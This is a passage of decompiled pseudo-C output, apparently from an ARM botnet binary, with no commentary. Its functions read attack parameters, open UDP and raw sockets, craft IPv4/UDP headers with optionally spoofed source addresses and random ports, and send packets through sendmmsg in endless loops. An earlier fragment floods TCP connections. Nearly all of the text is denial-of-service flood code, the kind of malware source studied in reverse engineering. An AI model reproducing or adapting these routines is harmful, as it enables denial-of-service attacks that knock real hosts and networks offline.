                              (DAT_0001492c +
                              (uVar1 + (uint)((ulonglong)uVar1 * (ulonglong)DAT_00014924 >> 0x22) *
                                       -6) * 4));
                pcVar11 = acStack_88;
              }
              iVar10 = FUN_00024774(auStack_308,0x200,pcVar11);
              if (0 < iVar10) {
                local_48 = 2;
                local_30 = 1;
                local_40 = 0;
                local_3c = 0;
                FUN_0003e4c4(iVar15,param_1);
                local_44 = *(undefined4 *)(extraout_r1 * 0x18 + param_2 + 0x10);
                local_48 = CONCAT22((ushort)(uVar16 >> 8) | (ushort)((uVar16 & 0xff) << 8),
                                    (undefined2)local_48);
                iVar14 = FUN_00049ebc(2,1,0);
                if (iVar14 == -1) {
                  *(undefined4 *)(iVar9 + (int)puVar3) = 0xffffffff;
                }
                else {
                  FUN_00041168(iVar14,4,0x800);
                  FUN_00049e74(iVar14,6,1,&local_30,4);
                  iVar12 = FUN_00049970(iVar14,&local_48,0x10);
                  if ((iVar12 == -1) && (piVar6 = (int *)FUN_00042ab8(), *piVar6 != 0x73)) {
                    FUN_0004ce30(iVar14);
                    *(undefined4 *)(iVar9 + (int)puVar3) = 0xffffffff;
                  }
                  else {
                    *(int *)(iVar9 + (int)puVar3) = iVar14;
                    if (-1 < iVar14) {
                      iVar12 = 0;
                      do {
                        iVar13 = FUN_00049d30(iVar14,auStack_308 + iVar12,iVar10 - iVar12,0x4000);
                        iVar12 = iVar12 + iVar13;
                        if (iVar13 < 1) goto LAB_00014654;
                      } while (iVar12 < iVar10);
                      if (iVar12 != iVar10) goto LAB_00014654;
                      *(undefined1 *)(iVar15 + iVar4) = 1;
                      uVar8 = FUN_000420dc(0);
                      *(undefined4 *)(iVar9 + iVar5) = uVar8;
                    }
                  }
                }
              }
              goto LAB_00014580;
            }
            if (*(char *)(iVar15 + iVar4) == '\x01') break;
            if ((local_714 & 3) == 0) {
              iVar10 = FUN_00049af4(uVar1,auStack_708,0x400);
              if (iVar10 == 0) goto LAB_00014654;
              if (iVar10 < 0) {
                piVar6 = (int *)FUN_00042ab8();
                if ((*piVar6 != 0xb) && (*piVar6 != 4)) goto LAB_00014654;
              }
            }
            iVar12 = *(int *)(iVar9 + iVar5);
            iVar10 = FUN_000420dc(0);
            if (iVar10 <= iVar12 + 8) goto LAB_00014580;
LAB_00014654:
            FUN_0004ce30(*(undefined4 *)(iVar9 + (int)puVar3));
            iVar15 = iVar15 + 1;
            *(undefined4 *)(iVar9 + (int)puVar3) = 0xffffffff;
            iVar9 = iVar9 + 4;
            if (iVar15 == iVar7) goto LAB_00014678;
          }
          iVar10 = 4;
          local_108[0] = 0;
          local_2c[0] = 0;
          local_30 = 4;
          do {
            iVar14 = 0;
            *(undefined4 *)(iVar10 + (int)local_108) = 0;
            iVar10 = iVar10 + 4;
          } while (iVar10 != 0x80);
          local_108[uVar1 >> 5] = local_108[uVar1 >> 5] | 1 << (uVar1 & 0x1f);
          local_34 = 1000;
          local_38 = 0;
          iVar10 = FUN_00041df0(uVar1 + 1,0,local_108,0,&local_38);
          if (iVar10 != 1) {
            if ((iVar10 != -1) &&
               (iVar12 = *(int *)(iVar9 + iVar5), iVar10 = FUN_000420dc(0), iVar10 <= iVar12 + 5))
            goto LAB_00014580;
            goto LAB_00014654;
          }
          FUN_00049a28(*(undefined4 *)(iVar9 + (int)puVar3),1,4,local_2c,&local_30);
          if (local_2c[0] != 0) goto LAB_00014654;
          *(undefined1 *)(iVar15 + iVar4) = 2;
LAB_00014580:
          iVar15 = iVar15 + 1;
          iVar9 = iVar9 + 4;
        } while (iVar15 != iVar7);
LAB_00014678:
        local_714 = local_714 + 1;
      } while( true );
    }
    FUN_0004b1e0(puVar3);
    FUN_0004b1e0(iVar4);
    FUN_0004b1e0(iVar5);
  }
  return;
}

// ---------------------------------------------------------
// Function: FUN_00014934 @ 00014934
// ---------------------------------------------------------

void FUN_00014934(int param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  ushort uVar1;
  undefined2 uVar2;
  int iVar3;
  int iVar4;
  uint uVar5;
  int iVar6;
  int *piVar7;
  undefined4 *extraout_r1;
  uint uVar8;
  int iVar9;
  int iVar10;
  undefined4 *puVar11;
  undefined4 uVar12;
  int iVar13;
  int iVar14;
  ushort local_3c;
  undefined4 local_38;
  undefined4 local_34;
  undefined4 local_30;
  undefined4 local_2c;
  
  iVar3 = FUN_0004aa7c(param_1,4);
  iVar4 = FUN_0004aa7c(param_1,4);
  uVar1 = FUN_0000b7d0(param_3,param_4,7,0xffff);
  uVar5 = FUN_0000b7d0(param_3,param_4,6,0xffff);
  if (iVar4 == 0 || iVar3 == 0) {
LAB_00014ce4:
    FUN_0004b1e0(iVar3);
    FUN_0004b1e0(iVar4);
    return;
  }
  iVar9 = 0;
  if (param_1 != 0) {
    do {
      *(undefined4 *)(iVar4 + iVar9 * 4) = 0xffffffff;
      iVar9 = iVar9 + 1;
    } while (iVar9 != param_1);
  }
  iVar9 = uVar5 * 0x10000;
  uVar8 = uVar5 & 0xffff;
  if (iVar9 != -0x10000) {
    uVar8 = uVar5 & 0xff;
  }
  local_2c = 0;
  local_38 = 0;
  local_34 = 0;
  local_30 = 0;
  if (iVar9 != -0x10000) {
    local_3c = (ushort)(byte)((uint)iVar9 >> 0x18) | (ushort)(uVar8 << 8);
  }
  else {
    local_3c = FUN_00033818();
  }
  if (param_1 != 0) {
    iVar9 = 0;
    iVar14 = 0;
    iVar13 = 0;
    do {
      iVar6 = FUN_0004aa7c(0x5dc,1);
      *(int *)(iVar14 + iVar3) = iVar6;
      if (iVar6 == 0) {
        if (0 < iVar9) {
          iVar13 = 0;
          iVar14 = 0;
          do {
            iVar14 = iVar14 + 1;
            if (-1 < *(int *)(iVar13 + iVar4)) {
              FUN_0004ce30();
            }
            FUN_0004b1e0(*(undefined4 *)(iVar13 + iVar3));
            iVar13 = iVar13 + 4;
          } while (iVar14 != iVar9);
        }
        goto LAB_00014ce4;
      }
      if (uVar1 == 0xffff) {
        uVar2 = FUN_00033818();
        *(undefined2 *)(param_2 + iVar13 + 2) = uVar2;
      }
      else {
        *(ushort *)(param_2 + iVar13 + 2) = uVar1 >> 8 | uVar1 << 8;
      }
      iVar10 = param_2 + iVar13;
      iVar6 = FUN_00049ebc(2,2,0x11);
      iVar13 = iVar13 + 0x18;
      puVar11 = &local_38;
      *(int *)(iVar14 + iVar4) = iVar6;
      if (iVar6 == -1) {
        if (0 < iVar9) {
          iVar14 = 0;
          iVar13 = 0;
          do {
            iVar14 = iVar14 + 1;
            if (-1 < *(int *)(iVar13 + iVar4)) {
              FUN_0004ce30(*(int *)(iVar13 + iVar4),puVar11);
            }
            FUN_0004b1e0(*(undefined4 *)(iVar13 + iVar3));
            iVar13 = iVar13 + 4;
            puVar11 = extraout_r1;
          } while (iVar14 != iVar9);
        }
        goto LAB_00014ce4;
      }
      local_34 = 0;
      local_38 = CONCAT22(local_3c,2);
      FUN_000498e8(iVar6,puVar11,0x10);
      iVar9 = iVar9 + 1;
      if (*(byte *)(iVar10 + 0x14) < 0x20) {
        uVar8 = *(uint *)(iVar10 + 0x10);
        uVar5 = FUN_00033818();
        uVar5 = (uVar8 >> 0x18 | (uVar8 & 0xff0000) >> 8 | (uVar8 & 0xff00) << 8 | uVar8 << 0x18) +
                (uVar5 >> *(sbyte *)(iVar10 + 0x14));
        *(uint *)(iVar10 + 4) =
             uVar5 >> 0x18 | (uVar5 & 0xff0000) >> 8 | (uVar5 & 0xff00) << 8 | uVar5 * 0x1000000;
      }
      FUN_00049970(*(undefined4 *)(iVar14 + iVar4),iVar10,0x10);
      iVar14 = iVar14 + 4;
    } while (iVar9 != param_1);
  }
  do {
    iVar9 = 0;
    while (iVar9 < param_1) {
      uVar12 = *(undefined4 *)(iVar3 + iVar9 * 4);
      uVar2 = FUN_000339ac(700,0x4b0);
      FUN_00033a48(uVar12,uVar2);
      iVar13 = FUN_00049d30(*(undefined4 *)(iVar4 + iVar9 * 4),uVar12,uVar2,0x4000);
      puVar11 = (undefined4 *)(iVar4 + iVar9 * 4);
      if (iVar13 < 0) {
        piVar7 = (int *)FUN_00042ab8();
        if ((*piVar7 == 0xb) || (*piVar7 == 4)) goto LAB_00014b48;
LAB_00014bfc:
        iVar9 = iVar9 + 1;
      }
      else {
LAB_00014b48:
        uVar2 = FUN_000339ac(700,0x4b0);
        FUN_00033a48(uVar12,uVar2);
        iVar13 = FUN_00049d30(*puVar11,uVar12,uVar2,0x4000);
        if (iVar13 < 0) {
          piVar7 = (int *)FUN_00042ab8();
          if ((*piVar7 != 0xb) && (*piVar7 != 4)) goto LAB_00014bfc;
        }
        uVar2 = FUN_000339ac(700,0x4b0);
        FUN_00033a48(uVar12,uVar2);
        iVar13 = FUN_00049d30(*puVar11,uVar12,uVar2,0x4000);
        if (iVar13 < 0) {
          piVar7 = (int *)FUN_00042ab8();
          if ((*piVar7 == 0xb) || (*piVar7 == 4)) goto LAB_00014bc0;
          iVar9 = iVar9 + 1;
        }
        else {
LAB_00014bc0:
          uVar2 = FUN_000339ac(700,0x4b0);
          FUN_00033a48(uVar12,uVar2);
          iVar13 = FUN_00049d30(*puVar11,uVar12,uVar2,0x4000);
          if (-1 < iVar13) goto LAB_00014bfc;
          FUN_00042ab8();
          iVar9 = iVar9 + 1;
        }
      }
    }
  } while( true );
}

// ---------------------------------------------------------
// Function: FUN_00014d4c @ 00014d4c
// ---------------------------------------------------------

void FUN_00014d4c(int param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  char cVar1;
  char cVar2;
  ushort uVar3;
  ushort uVar4;
  undefined2 uVar5;
  uint uVar6;
  int iVar7;
  int iVar8;
  int iVar9;
  int iVar10;
  uint uVar11;
  undefined4 uVar12;
  int iVar13;
  uint local_54;
  int local_50;
  int local_4c;
  undefined4 local_48;
  undefined4 local_44;
  undefined4 local_40;
  undefined4 local_3c;
  undefined4 local_38;
  undefined4 local_34;
  int local_30;
  int local_2c [2];
  
  uVar3 = FUN_0000b7d0(param_3,param_4,7,0xffff);
  uVar6 = FUN_0000b7d0(param_3,param_4,6,0xffff);
  uVar4 = FUN_0000b7d0(param_3,param_4,0,0x200);
  cVar1 = FUN_0000b7d0(param_3,param_4,1,1);
  local_2c[0] = FUN_0000b7d0(param_3,param_4,2,0xffffffff);
  local_30 = FUN_0000b7d0(param_3,param_4,4,0xffffffff);
  cVar2 = FUN_0000b7d0(param_3,param_4,5,0);
  if (uVar4 == 0) {
    uVar4 = 1;
  }
  else if (0x578 < uVar4) {
    uVar4 = 0x578;
  }
  if (param_1 != 0) {
    iVar7 = FUN_0004aa7c(param_1,4);
    iVar8 = FUN_0004aa7c(param_1,4);
    if (iVar8 != 0 && iVar7 != 0) {
      iVar10 = 0;
      do {
        *(undefined4 *)(iVar8 + iVar10 * 4) = 0xffffffff;
        iVar10 = iVar10 + 1;
      } while (iVar10 != param_1);
      local_54 = uVar6 & 0xffff;
      if ((uVar6 & 0xffff) == 0xffff) {
        local_54 = FUN_00033818();
        local_54 = local_54 & 0x7fff;
      }
      if (param_1 != 0) {
        iVar10 = 0;
        local_4c = 0;
        local_50 = 0;
        do {
          local_34 = 1;
          iVar9 = FUN_0004aa7c(1,0x5dc);
          *(int *)(iVar10 + iVar7) = iVar9;
          if (iVar9 == 0) {
LAB_00015080:
            iVar10 = 0;
            iVar9 = 0;
            do {
              iVar9 = iVar9 + 1;
              if (-1 < *(int *)(iVar10 + iVar8)) {
                FUN_0004ce30();
              }
              FUN_0004b1e0(*(undefined4 *)(iVar10 + iVar7));
              iVar10 = iVar10 + 4;
            } while (iVar9 != param_1);
            goto LAB_000150ac;
          }
          if (uVar3 == 0xffff) {
            uVar5 = FUN_00033818();
            *(undefined2 *)(param_2 + local_50 + 2) = uVar5;
            iVar9 = FUN_00049ebc(2,2,0x11);
            *(int *)(iVar10 + iVar8) = iVar9;
          }
          else {
            *(ushort *)(param_2 + local_50 + 2) = uVar3 >> 8 | uVar3 << 8;
            iVar9 = FUN_00049ebc(2,2,0x11);
            *(int *)(iVar10 + iVar8) = iVar9;
          }
          if (iVar9 == -1) goto LAB_00015080;
          iVar13 = param_2 + local_50;
          FUN_00049e74(iVar9,1,2,&local_34,4);
          if (-1 < local_2c[0]) {
            FUN_00049e74(*(undefined4 *)(iVar10 + iVar8),0,1,local_2c,4);
          }
          if (0 < local_30) {
            FUN_00049e74(*(undefined4 *)(iVar10 + iVar8),0,2,&local_30,4);
          }
          if (cVar2 != '\0') {
            local_38 = 2;
            FUN_00049e74(*(undefined4 *)(iVar10 + iVar8),0,10,&local_38,4);
          }
          iVar9 = (local_54 + local_4c) * 0x10000;
          local_40 = 0;
          local_3c = 0;
          local_44 = 0;
          local_48 = CONCAT22((ushort)((uint)iVar9 >> 8) | (ushort)(byte)((uint)iVar9 >> 0x18),2);
          iVar9 = FUN_000498e8(*(undefined4 *)(iVar10 + iVar8),&local_48,0x10);
          if (iVar9 != 0) {
            local_48 = local_48 & 0xffff;
            FUN_000498e8(*(undefined4 *)(iVar10 + iVar8),&local_48,0x10);
          }
          if (*(byte *)(iVar13 + 0x14) < 0x20) {
            uVar11 = *(uint *)(iVar13 + 0x10);
            uVar6 = FUN_00033818();
            uVar6 = (uVar11 >> 0x18 | (uVar11 & 0xff0000) >> 8 | (uVar11 & 0xff00) << 8 |
                    uVar11 << 0x18) + (uVar6 >> *(sbyte *)(iVar13 + 0x14));
            *(uint *)(iVar13 + 4) =
                 uVar6 >> 0x18 | (uVar6 & 0xff0000) >> 8 | (uVar6 & 0xff00) << 8 | uVar6 * 0x1000000
            ;
          }
          local_4c = local_4c + 1;
          FUN_00049970(*(undefined4 *)(iVar10 + iVar8),iVar13,0x10);
          local_50 = local_50 + 0x18;
          iVar10 = iVar10 + 4;
        } while (local_4c != param_1);
      }
      if (cVar1 == '\0') {
        iVar10 = 0;
        do {
          while (param_1 <= iVar10) {
            iVar10 = 0;
          }
          FUN_00049d30(*(undefined4 *)(iVar8 + iVar10 * 4),*(undefined4 *)(iVar7 + iVar10 * 4),uVar4
                       ,0x4000);
          iVar10 = iVar10 + 1;
        } while( true );
      }
      do {
        for (iVar10 = 0; iVar10 < param_1; iVar10 = iVar10 + 1) {
          uVar12 = *(undefined4 *)(iVar7 + iVar10 * 4);
          FUN_00033a48(uVar12,uVar4);
          FUN_00049d30(*(undefined4 *)(iVar8 + iVar10 * 4),uVar12,uVar4,0x4000);
        }
      } while( true );
    }
LAB_000150ac:
    FUN_0004b1e0(iVar7);
    FUN_0004b1e0(iVar8);
  }
  return;
}

// ---------------------------------------------------------
// Function: FUN_000151cc @ 000151cc
// ---------------------------------------------------------

void FUN_000151cc(int param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  byte bVar1;
  byte bVar2;
  char cVar3;
  ushort uVar4;
  ushort uVar5;
  ushort uVar6;
  undefined2 uVar7;
  int iVar8;
  int iVar9;
  int iVar10;
  int iVar11;
  undefined4 uVar12;
  uint uVar13;
  byte *pbVar14;
  uint uVar15;
  undefined4 local_34;
  uint local_30;
  int local_2c [2];
  
  iVar8 = FUN_0004aa7c(param_1,4);
  bVar1 = FUN_0000b7d0(param_3,param_4,2,0);
  uVar4 = FUN_0000b7d0(param_3,param_4,3,0xffff);
  bVar2 = FUN_0000b7d0(param_3,param_4,4,0x40);
  cVar3 = FUN_0000b7d0(param_3,param_4,5,0);
  uVar5 = FUN_0000b7d0(param_3,param_4,6,0xffff);
  uVar6 = FUN_0000b7d0(param_3,param_4,7,0x6987);
  if (iVar8 != 0) {
    FUN_0003bf9c(3);
    iVar9 = FUN_0003bec8(3,&local_30);
    if (((iVar9 == 0) || ((int)local_30 < 1)) || (0x60 < (int)local_30)) {
      FUN_0003beec(3);
    }
    else {
      iVar10 = FUN_00049ebc(2,3,0x11);
      if (iVar10 != -1) {
        local_2c[0] = 1;
        iVar11 = FUN_00049e74(iVar10,0,3,local_2c,4);
        if (iVar11 != -1) {
          local_2c[0] = 0;
          if (param_1 != 0) {
            do {
              iVar11 = local_2c[0];
              uVar12 = FUN_0004aa7c(0x80,1);
              *(undefined4 *)(iVar8 + iVar11 * 4) = uVar12;
              pbVar14 = *(byte **)(iVar8 + local_2c[0] * 4);
              if (pbVar14 == (byte *)0x0) {
                return;
              }
              *pbVar14 = *pbVar14 & 0x4f | 0x40;
              *pbVar14 = *pbVar14 & 0xf5 | 5;
              pbVar14[1] = bVar1;
              iVar11 = local_30 * 0x10000 + 0x200000;
              *(ushort *)(pbVar14 + 2) =
                   (ushort)((uint)iVar11 >> 8) | (ushort)(byte)((uint)iVar11 >> 0x18);
              iVar11 = ((local_30 & 0xffff) + 0xc) * 0x10000;
              pbVar14[8] = bVar2;
              *(ushort *)(pbVar14 + 4) = uVar4 >> 8 | uVar4 << 8;
              if (cVar3 != '\0') {
                pbVar14[6] = 0x40;
                pbVar14[7] = 0;
              }
              pbVar14[9] = 0x11;
              *(undefined4 *)(pbVar14 + 0xc) = *DAT_00015648;
              uVar12 = *(undefined4 *)(local_2c[0] * 0x18 + param_2 + 0x10);
              *(ushort *)(pbVar14 + 0x14) = uVar5 >> 8 | uVar5 << 8;
              *(undefined4 *)(pbVar14 + 0x10) = uVar12;
              *(ushort *)(pbVar14 + 0x18) =
                   (ushort)((uint)iVar11 >> 8) | (ushort)(byte)((uint)iVar11 >> 0x18);
              *(ushort *)(pbVar14 + 0x16) = uVar6 >> 8 | uVar6 << 8;
              local_34 = 0xffffffff;
              thunk_FUN_0003cfdc(pbVar14 + 0x1c,&local_34,4);
              FUN_0003cdb0(pbVar14 + 0x20,iVar9,local_30);
              local_2c[0] = local_2c[0] + 1;
            } while (local_2c[0] < param_1);
          }
          do {
            do {
            } while (param_1 == 0);
            do {
              local_2c[0] = 0;
              do {
                iVar9 = local_2c[0] * 0x18 + param_2;
                iVar11 = *(int *)(iVar8 + local_2c[0] * 4);
                if (*(byte *)(iVar9 + 0x14) < 0x20) {
                  uVar15 = *(uint *)(iVar9 + 0x10);
                  uVar13 = FUN_00033818();
                  uVar13 = (uVar15 >> 0x18 | (uVar15 & 0xff0000) >> 8 | (uVar15 & 0xff00) << 8 |
                           uVar15 << 0x18) +
                           (uVar13 >> *(sbyte *)(local_2c[0] * 0x18 + param_2 + 0x14));
                  *(uint *)(iVar11 + 0x10) =
                       uVar13 >> 0x18 | (uVar13 & 0xff0000) >> 8 | (uVar13 & 0xff00) << 8 |
                       uVar13 * 0x1000000;
                }
                if (uVar4 == 0xffff) {
                  uVar7 = FUN_00033818();
                  *(undefined2 *)(iVar11 + 4) = uVar7;
                }
                if (uVar5 == 0xffff) {
                  uVar7 = FUN_00033818();
                  *(undefined2 *)(iVar11 + 0x14) = uVar7;
                }
                if (uVar6 == 0xffff) {
                  uVar7 = FUN_00033818();
                  *(undefined2 *)(iVar11 + 0x16) = uVar7;
                }
                *(undefined2 *)(iVar11 + 10) = 0;
                uVar7 = FUN_0001621c(iVar11,0x14);
                *(undefined2 *)(iVar11 + 10) = uVar7;
                *(undefined2 *)(iVar11 + 0x1a) = 0;
                uVar7 = FUN_0001626c(iVar11,iVar11 + 0x14,*(undefined2 *)(iVar11 + 0x18),
                                     local_30 + 0xc);
                *(undefined2 *)(iVar11 + 0x1a) = uVar7;
                iVar9 = local_2c[0] * 0x18 + param_2;
                *(undefined2 *)(iVar9 + 2) = *(undefined2 *)(iVar11 + 0x16);
                FUN_00049dec(iVar10,iVar11,local_30 + 0x20,0x4000,iVar9,0x10);
                local_2c[0] = local_2c[0] + 1;
              } while (local_2c[0] < param_1);
            } while (param_1 != 0);
          } while( true );
        }
        FUN_0004ce30(iVar10);
      }
    }
  }
  return;
}

// ---------------------------------------------------------
// Function: FUN_0001564c @ 0001564c
// ---------------------------------------------------------

/* WARNING: Type propagation algorithm not settling */

void FUN_0001564c(uint param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  int iVar1;
  int iVar2;
  byte bVar3;
  byte bVar4;
  char cVar5;
  char cVar6;
  ushort uVar7;
  ushort uVar8;
  ushort uVar9;
  undefined2 uVar10;
  int iVar11;
  uint uVar12;
  int iVar13;
  int iVar14;
  int iVar15;
  undefined4 uVar16;
  uint uVar17;
  int *piVar18;
  int extraout_r1;
  undefined4 uVar19;
  undefined4 uVar20;
  uint uVar21;
  int iVar22;
  undefined4 *puVar23;
  byte *pbVar24;
  undefined4 *puVar25;
  uint uVar26;
  int local_1008;
  int local_1004;
  uint local_fc8;
  undefined4 local_fbc [512];
  undefined4 local_7bc;
  undefined4 auStack_7b8 [255];
  int local_3bc [128];
  undefined1 auStack_1ba [130];
  undefined1 auStack_138 [260];
  int local_34;
  int local_30;
  uint local_2c [2];
  
  iVar11 = FUN_0004aa7c(param_1,4);
  bVar3 = FUN_0000b7d0(param_3,param_4,2,0);
  uVar7 = FUN_0000b7d0(param_3,param_4,3,0xffff);
  bVar4 = FUN_0000b7d0(param_3,param_4,4,0x40);
  cVar5 = FUN_0000b7d0(param_3,param_4,5,0);
  uVar8 = FUN_0000b7d0(param_3,param_4,6,0xffff);
  uVar9 = FUN_0000b7d0(param_3,param_4,7,0xffff);
  uVar12 = FUN_0000b7d0(param_3,param_4,0,0x200);
  cVar6 = FUN_0000b7d0(param_3,param_4,1,1);
  iVar13 = FUN_0000b764(param_3,param_4,0x19,*DAT_00015efc);
  if (iVar11 != 0) {
    iVar14 = FUN_00049ebc(2,3,0x11);
    if (iVar14 == -1) {
      FUN_0004b1e0(iVar11);
    }
    else {
      local_2c[0] = 1;
      iVar15 = FUN_00049e74(iVar14,0,3,local_2c,4);
      if (iVar15 != -1) {
        uVar12 = uVar12 & 0xffff;
        if (0x5b3 < uVar12) {
          uVar12 = 0x5b4;
        }
        local_2c[0] = 0;
        if (param_1 != 0) {
          do {
            uVar17 = local_2c[0];
            uVar16 = FUN_0004aa7c(0x5e6,1);
            *(undefined4 *)(iVar11 + uVar17 * 4) = uVar16;
            iVar1 = local_2c[0] * 0x18;
            iVar15 = (uVar12 + 0x1c) * 0x10000;
            pbVar24 = *(byte **)(iVar11 + local_2c[0] * 4);
            local_2c[0] = local_2c[0] + 1;
            iVar22 = (uVar12 + 8) * 0x10000;
            if (pbVar24 == (byte *)0x0) {
              return;
            }
            *pbVar24 = *pbVar24 & 0x4f | 0x40;
            *pbVar24 = *pbVar24 & 0xf5 | 5;
            pbVar24[1] = bVar3;
            pbVar24[8] = bVar4;
            pbVar24[9] = 0x11;
            *(ushort *)(pbVar24 + 2) =
                 (ushort)((uint)iVar15 >> 8) | (ushort)(byte)((uint)iVar15 >> 0x18);
            *(int *)(pbVar24 + 0xc) = iVar13;
            if (cVar5 != '\0') {
              pbVar24[6] = 0x40;
              pbVar24[7] = 0;
            }
            uVar16 = *(undefined4 *)(iVar1 + param_2 + 0x10);
            *(ushort *)(pbVar24 + 4) = uVar7 >> 8 | uVar7 << 8;
            *(undefined4 *)(pbVar24 + 0x10) = uVar16;
            *(ushort *)(pbVar24 + 0x14) = uVar8 >> 8 | uVar8 << 8;
            *(ushort *)(pbVar24 + 0x18) =
                 (ushort)((uint)iVar22 >> 8) | (ushort)(byte)((uint)iVar22 >> 0x18);
            *(ushort *)(pbVar24 + 0x16) = uVar9 >> 8 | uVar9 << 8;
          } while ((int)local_2c[0] < (int)param_1);
        }
        local_1004 = uVar12 + 8;
        local_1008 = uVar12 + 0x1c;
        if (*DAT_00015f00 < 0) {
          local_30 = 0;
          local_34 = 0;
          iVar15 = FUN_00042154(auStack_1ba);
          if (iVar15 == 0) {
            FUN_000466d0(auStack_138,DAT_00015f04,&local_30,&local_34);
            if ((local_30 < 4) && ((local_30 != 3 || (local_34 < 0)))) {
              *DAT_00015f00 = 0;
            }
            else {
              *DAT_00015f00 = 1;
            }
          }
          else {
            *DAT_00015f00 = 0;
          }
        }
        uVar17 = param_1;
        if (param_1 != 0) {
          uVar17 = 1;
        }
LAB_000159c4:
        do {
          if (*DAT_00015f00 == 0) {
            uVar26 = 0;
          }
          else {
            uVar26 = uVar17 & 1;
          }
          if (uVar26 != 0) {
LAB_000159e4:
            if (param_1 < 0x40) {
              FUN_00047be0(local_fbc,0,param_1 << 5);
              local_fc8 = param_1;
              if (param_1 == 0) goto LAB_000159c4;
            }
            else {
              FUN_00047be0(local_fbc,0,0x800);
              local_fc8 = 0x40;
            }
            piVar18 = local_3bc;
            iVar15 = 0;
            puVar25 = local_fbc;
            do {
              FUN_0003e4c4(iVar15,param_1);
              puVar23 = (undefined4 *)(extraout_r1 * 0x18 + param_2);
              iVar22 = *(int *)(iVar11 + extraout_r1 * 4);
              if (*(byte *)(puVar23 + 5) < 0x20) {
                uVar21 = puVar23[4];
                uVar26 = FUN_00033818();
                uVar26 = (uVar21 >> 0x18 | (uVar21 & 0xff0000) >> 8 | (uVar21 & 0xff00) << 8 |
                         uVar21 << 0x18) + (uVar26 >> *(sbyte *)(puVar23 + 5));
                *(uint *)(iVar22 + 0x10) =
                     uVar26 >> 0x18 | (uVar26 & 0xff0000) >> 8 | (uVar26 & 0xff00) << 8 |
                     uVar26 * 0x1000000;
              }
              if (iVar13 == -1) {
                uVar16 = FUN_00033818();
                *(undefined4 *)(iVar22 + 0xc) = uVar16;
              }
              if (uVar7 == 0xffff) {
                uVar10 = FUN_00033818();
                *(undefined2 *)(iVar22 + 4) = uVar10;
              }
              if (uVar8 == 0xffff) {
                uVar10 = FUN_00033818();
                *(undefined2 *)(iVar22 + 0x14) = uVar10;
              }
              if (uVar9 == 0xffff) {
                uVar10 = FUN_00033818();
                *(undefined2 *)(iVar22 + 0x16) = uVar10;
              }
              if (cVar6 != '\0') {
                FUN_00033a48(iVar22 + 0x1c,uVar12);
              }
              *(undefined2 *)(iVar22 + 10) = 0;
              uVar10 = FUN_0001621c(iVar22,0x14);
              *(undefined2 *)(iVar22 + 10) = uVar10;
              *(undefined2 *)(iVar22 + 0x1a) = 0;
              uVar10 = FUN_0001626c(iVar22,iVar22 + 0x14,*(undefined2 *)(iVar22 + 0x18),local_1004);
              *(undefined2 *)(iVar22 + 0x1a) = uVar10;
              uVar16 = puVar23[1];
              uVar19 = puVar23[2];
              uVar20 = puVar23[3];
              iVar1 = iVar15 * 0x10;
              iVar2 = iVar15 * 4;
              (&local_7bc)[iVar2] = *puVar23;
              auStack_7b8[iVar15 * 4] = uVar16;
              auStack_7b8[iVar15 * 4 + 1] = uVar19;
              auStack_7b8[iVar15 * 4 + 2] = uVar20;
              iVar15 = iVar15 + 1;
              uVar10 = *(undefined2 *)(iVar22 + 0x16);
              piVar18[1] = local_1008;
              *piVar18 = iVar22;
              puVar25[2] = piVar18;
              *puVar25 = &local_7bc + iVar2;
              puVar25[1] = 0x10;
              puVar25[3] = 1;
              *(undefined2 *)((int)&local_7bc + iVar1 + 2) = uVar10;
              piVar18 = piVar18 + 2;
              puVar25 = puVar25 + 8;
            } while (iVar15 < (int)local_fc8);
            if (local_fc8 != 0) {
              uVar26 = 0;
              do {
                iVar15 = FUN_000410a0(0x176,iVar14,local_fbc + uVar26 * 8,local_fc8 - uVar26,0x4000)
                ;
                if (iVar15 < 0) {
                  piVar18 = (int *)FUN_00042ab8();
                  if (*piVar18 != 4 && *piVar18 != 0xb) goto code_r0x00015c48;
                }
                else {
                  uVar26 = uVar26 + iVar15;
                }
                if (local_fc8 <= uVar26) break;
              } while( true );
            }
            goto LAB_000159c4;
          }
LAB_00015c68:
          local_2c[0] = uVar26;
          if (param_1 != 0) {
            do {
              iVar15 = uVar26 * 0x18 + param_2;
              iVar22 = *(int *)(iVar11 + uVar26 * 4);
              local_2c[0] = uVar26;
              if (*(byte *)(iVar15 + 0x14) < 0x20) {
                uVar21 = *(uint *)(iVar15 + 0x10);
                uVar26 = FUN_00033818();
                uVar26 = (uVar21 >> 0x18 | (uVar21 & 0xff0000) >> 8 | (uVar21 & 0xff00) << 8 |
                         uVar21 << 0x18) +
                         (uVar26 >> *(sbyte *)(local_2c[0] * 0x18 + param_2 + 0x14));
                *(uint *)(iVar22 + 0x10) =
                     uVar26 >> 0x18 | (uVar26 & 0xff0000) >> 8 | (uVar26 & 0xff00) << 8 |
                     uVar26 * 0x1000000;
              }
              if (iVar13 == -1) {
                uVar16 = FUN_00033818();
                *(undefined4 *)(iVar22 + 0xc) = uVar16;
              }
              if (uVar7 == 0xffff) {
                uVar10 = FUN_00033818();
                *(undefined2 *)(iVar22 + 4) = uVar10;
              }
              if (uVar8 == 0xffff) {
                uVar10 = FUN_00033818();
                *(undefined2 *)(iVar22 + 0x14) = uVar10;
              }
              if (uVar9 == 0xffff) {
                uVar10 = FUN_00033818();
                *(undefined2 *)(iVar22 + 0x16) = uVar10;
              }
              if (cVar6 != '\0') {
                FUN_00033a48(iVar22 + 0x1c,uVar12);
              }
              *(undefined2 *)(iVar22 + 10) = 0;
              uVar10 = FUN_0001621c(iVar22,0x14);
              *(undefined2 *)(iVar22 + 10) = uVar10;
              *(undefined2 *)(iVar22 + 0x1a) = 0;
              uVar10 = FUN_0001626c(iVar22,iVar22 + 0x14,*(undefined2 *)(iVar22 + 0x18),local_1004);
              *(undefined2 *)(iVar22 + 0x1a) = uVar10;
              iVar15 = local_2c[0] * 0x18 + param_2;
              *(undefined2 *)(iVar15 + 2) = *(undefined2 *)(iVar22 + 0x16);
              FUN_00049dec(iVar14,iVar22,local_1008,0x4000,iVar15,0x10);
              uVar26 = local_2c[0] + 1;
              local_2c[0] = uVar26;
            } while ((int)uVar26 < (int)param_1);
          }
        } while( true );
      }
      FUN_0004ce30(iVar14);
    }
  }
  return;
code_r0x00015c48:
  if (*DAT_00015f00 == 0) {
    uVar26 = 0;
  }
  else {
    uVar26 = uVar17 & 1;
  }
  if (uVar26 == 0) goto LAB_00015c68;
  goto LAB_000159e4;
}

// ---------------------------------------------------------
